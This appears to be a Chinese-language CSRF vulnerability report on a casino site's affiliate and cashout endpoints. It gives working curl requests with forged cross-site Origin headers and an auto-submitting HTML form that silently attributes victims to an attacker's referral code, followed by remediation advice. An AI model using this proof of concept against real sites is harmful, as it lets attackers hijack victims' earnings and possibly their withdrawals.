# biggerz 联盟归因写面 CSRF：SameSite=None + 零 Origin 校验 + 接受 form 简单请求

> **资金链路判定：前半段 positive（归因实锤），后半段未闭环（需受害者真实投注）。**
> 一次跨站请求即可把任意已登录玩家**永久**归因到攻击者推荐码，此后其全部投注按 **10% Wager Share** 结算给攻击者，且归因一次性、不可撤销。
> 同根因还覆盖提现写口 `POST /nitro/wallet/cashout`（外部 Origin 与同源基线逐字节同响应），该口另缺 OTP 二次凭据门（`cashout-otp` → `otp_disabled`）。
> 本轮被推荐人 `total_wagered=0`，佣金搬运口恒 422 `No commission available to transfer`，**未观察到资金入账** —— 报告时必须区分「归因成立」与「已入账」。

## 0. 适用面与前置条件

- 目标形态：Nuxt 3 Nitro SSR（响应头 `via: 1.1 Caddy`；业务接口挂 `/nitro/*` 前缀，读接口另有 `/api/*`）。
- 攻击者侧：一个免费自建账号即可；`GET /nitro/affiliate/campaigns` 取 `campaign_code`（形如 `f12355e433`）。
- 受害者侧：已登录（持 `_casino_session`），且**此前从未被任何推荐码归因**（归因一次性、不可改，这是硬前提）。
- Cookie 属性（注册响应原文，实测）：`Set-Cookie: _casino_session=...; domain=biggerz.com; path=/; HttpOnly; Secure; SameSite=None`
- 直连：`curl --noproxy '*'`（本机有代理会污染结论）。

## 1. 根因三要素（缺一不成 CSRF）

1. **Cookie 跨站可带**：`SameSite=None` + `Secure`，浏览器在第三方页面发起的 POST 中自动携带。
2. **服务端零来源校验**：`Origin` / `Referer` / `Sec-Fetch-Site` 一个都不看（连伪造的 `X-CSRF-Token` 也不参与校验）。
3. **接受 CORS-safelisted 简单请求**：`application/x-www-form-urlencoded`（或 `multipart/form-data`、`text/plain`）→ 浏览器不预检，也不需要预检响应里的 ACAO。

三者同时成立才表现为「外部 Origin 下与同源基线逐字节同响应」。

## 2. 最小复现（4 步）

前置：两个自建账号 —— A = 攻击者（持有 campaign_code），C = 受害者（未归因）。

### 步骤 0：C 基线（证明未被归因）

```bash
H=https://www.biggerz.com
curl -s --noproxy '*' "$H/nitro/affiliate/referred-users" \
  -H "Cookie: _casino_session=<C的JWT>"
# 期望：200  {"referred_users":[],"next_cursor":null}
```

### 步骤 1：跨站简单请求归因（核心 PoC）

```bash
curl -s --noproxy '*' -X POST "$H/nitro/affiliate/attribute-registration" \
  -H "Cookie: _casino_session=<C的JWT>" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Origin: https://evil.example' \
  -H 'Referer: https://evil.example/x' \
  --data-binary 'code=<A的campaign_code>'
# 期望：HTTP 200, 19B, {"attributed":true}
```

- 必须是 `application/x-www-form-urlencoded` 才构成「浏览器无需预检的简单请求」。
- 实测 `application/json` + 外部 Origin 在 curl 下也返回 `{"attributed":true}`（说明服务端同样不校验），但 JSON 会触发预检，浏览器侧不可用 —— 报告里别用这条夸大。
- 无 Cookie 同端点 → `401`（唯一存在的门就是会话本身）。

### 步骤 2：攻击者侧回读（唯一可信的落库判据）

```bash
curl -s --noproxy '*' "$H/nitro/affiliate/referred-users" \
  -H "Cookie: _casino_session=<A的JWT>"
# 期望数组新增一项：
# {"user_id":"<C的uid>","campaign_id":"default:<A的uid>",
#  "total_deposits":0,"total_wagered":0,"commission_earned":0, ...}
```

**只看 `attributed:true` 不算数** —— 它可能只是 handler 回显。必须由攻击者会话回读出该 user_id 且 `campaign_id` 指向自己。

### 步骤 3：不可逆性（受害者无法自救）

```bash
curl -s --noproxy '*' -X POST "$H/nitro/affiliate/attribute-registration" \
  -H "Cookie: _casino_session=<C的JWT>" \
  -H 'Content-Type: application/json' \
  --data-binary '{"code":"<另一个有效code>"}'
# 期望：200 {"attributed":false,"reason":"already-attributed"}
```

### 浏览器侧 PoC 页面

```html
<form id="f" action="https://www.biggerz.com/nitro/affiliate/attribute-registration" method="POST">
  <input name="code" value="<A的campaign_code>">
</form>
<script>document.getElementById('f').submit();</script>
```

任意第三方站点嵌入即可；受害者访问即被归因，无任何提示。

## 3. 变现阶段（本轮未走通的最后一环，如实记录）

- 佣金规则（`GET /nitro/affiliate/plan`）：casino / sportsbook 均 **10% Wager Share**、daily 结算、`withdrawals_enabled=true`。
- 搬运口存在：`POST /nitro/affiliate/commission/transfer`，body 只需 `{"currency":"USD"}`。
- 本次被推荐人 `total_wagered=0` → 恒返回 `422`，Nuxt 错误页 `statusMessage="No commission available to transfer"`、`data={"reason":"zero"}`。
- 结论：归因拿到的是「受害者未来现金流的持续抽成权」，实际入账需受害者真实投注后才可 transfer。

## 4. 同根因的另一处写口：提现 POST /nitro/wallet/cashout

判法不是看状态码，而是**逐字节 md5 对照**（最强的「无防护层」证据）：

```bash
BODY='{"currency":"USDT","amount":"10","payment_method":"cpp_exchange-52","payment_action":"cashout","address":"0x1111111111111111111111111111111111111111","protocol":"ERcontrol channel0","original_currency":"USDT"}'

probe () {  # $1 = 变体说明；其余 curl 头由调用方补
  curl -s --noproxy '*' -o b.out -w "%{http_code} %{size_download} " \
    -X POST https://www.biggerz.com/nitro/wallet/cashout \
    -H "Cookie: _casino_session=<自有会话>" -H 'Content-Type: application/json' "$@" \
    --data-binary "$BODY"
  md5sum b.out
}
```

实测六变体**全部同响应**：`422 / 61B / md5 258c461936c4dc44b528dccb02e5403c`
`{"errors":{"amount":{"not_enough_money":"Not enough money"}}}`

| 变体 | 结果 |
|---|---|
| `Origin: https://www.biggerz.com`（同源基线） | 422 / 61B / 258c46… |
| `Origin: https://evil.example` | 同上，逐字节相同 |
| 不带 Origin | 同上 |
| `Content-Type: application/x-www-form-urlencoded`（跨站简单请求） | 同上 |
| `Sec-Fetch-Site: cross-site` | 同上 |
| 伪造 `X-CSRF-Token` + `Referer: https://evil.example/poc.html` | 同上（令牌不参与校验） |

**证明请求真的进了业务层（字段被逐项消费）**：

| 改动 | 响应 |
|---|---|
| `currency=ZZZ9` | 422 / 251B，`statusMessage="Could not verify withdrawal eligibility for this currency"` |
| `address=zzz-not-an-address` | 422 / 96B，`{"address":{"invalid":"is invalid"},"amount":{"not_enough_money":...}}` |
| `protocol=ZZZ9` | 422 / 151B，`{"protocol":{"inclusion":"is not included in the list"}}` |

⇒ 收款地址 `address` 与通道 `protocol` 都是客户端可控并被服务端逐项校验的字段。

**门的对照**：
- 会话门真实存在：无 Cookie + evil Origin → `401 / 169B`，`statusMessage="Sign in required"` ⇒ 利用前提是受害者已登录。
- **OTP 门缺失**：`POST /nitro/wallet/cashout-otp`（持会话、evil Origin）→ `403 / 165B`，`statusMessage="otp_disabled"`；
  同轮 `POST /nitro/wallet/vault/transfer` → `428 / 168B`，`statusMessage="otp_required"`
  ⇒ 缺 OTP 是 cashout 特有，不是全站统一行为。

**副作用回读**（未出账的原因）：
- `GET /api/player/payments` → 200 / 2B `[]`
- `GET /api/player/accounts?compatibility=false` → 200 / 12116B，45 个币种 `amount_cents=0` / `available_to_cashout_cents=0`，零差分
- 自建账号余额为 0，真实出账需受害者账面有余额；本轮未观察到资金变动。

## 5. 常见坑（失败时的排查顺序）

1. **必须 `--noproxy '*'`**，否则请求可能打到本机代理而不是源站。
2. **`attributed:true` ≠ 落库**：必须由攻击者会话回读 `referred-users` 差分，否则会把 handler 回显当成功。
3. **归因一次性**：测试号若已被任何码归因，第一步就返回 `already-attributed`，容易误判成「接口不可用」。换一个干净号，或先做基线。
4. **Content-Type 选型**：`application/x-www-form-urlencoded` 才是浏览器可用的跨站简单请求形态；curl 下 JSON 也成功但浏览器会预检失败，报告需注明。
5. **不要把 502 当防护**：本轮首发生 `502 / 16B` `"error code: 502"`（无 `via: Caddy`，CF 边缘瞬时失败），同请求重放即回到基线同响应 —— 502 不构成防护层证据。
6. **判断是否打到源站业务层**：响应头 `cf-cache-status: DYNAMIC` + `via: 1.1 Caddy`。
7. **死会话判活陷阱**：无效 `_casino_session` 在 `GET /api/player` 返回 `200 {"language":"en"}`（不是 401），会把死会话误判为活；要在 `/nitro/affiliate/campaigns`、`/nitro/affiliate/referred-users` 这类真身份端点上验。
8. **静态凭证校验和**：md5 对照要求请求体逐字节一致，任何字段改动（含空格）都会换 md5，务必用同一 `BODY` 变量。

## 6. 影响与边界

- **持久化收益劫持**：归因锁定后覆盖受害者整个账号生命周期，无法自助解绑；危害随活跃度线性增长。
- **财务行为泄露**：攻击者在 `referred-users` 里可直接读到受害者的 `user_id` / `total_deposits` / `total_wagered` / `commission_earned`。
- **规模化**：单页面可批量触发，无需除「访问」外的任何用户交互。
- **未证实**：本轮未产生真实佣金与出账；`cashout` 侧的跨站可用性也因自建号余额为 0 未走到「真出账」这一步（仅证到防护层为零 + 无 OTP）。

## 7. 修复建议

1. 所有状态变更接口强制校验 `Origin` / `Referer` 与站点白名单严格匹配，不匹配直接 403（不依赖浏览器行为）。
2. 引入 CSRF Token（双提交 cookie 或同源校验），并让服务端真正校验。
3. `_casino_session` 改 `SameSite=Lax`（跨站 POST 不带 cookie）；如需跨站嵌入则改用分区 cookie。
4. `cashout` 补齐 OTP / 二次凭据（当前为 `otp_disabled`），并对 `address` / `protocol` 做服务端白名单绑定。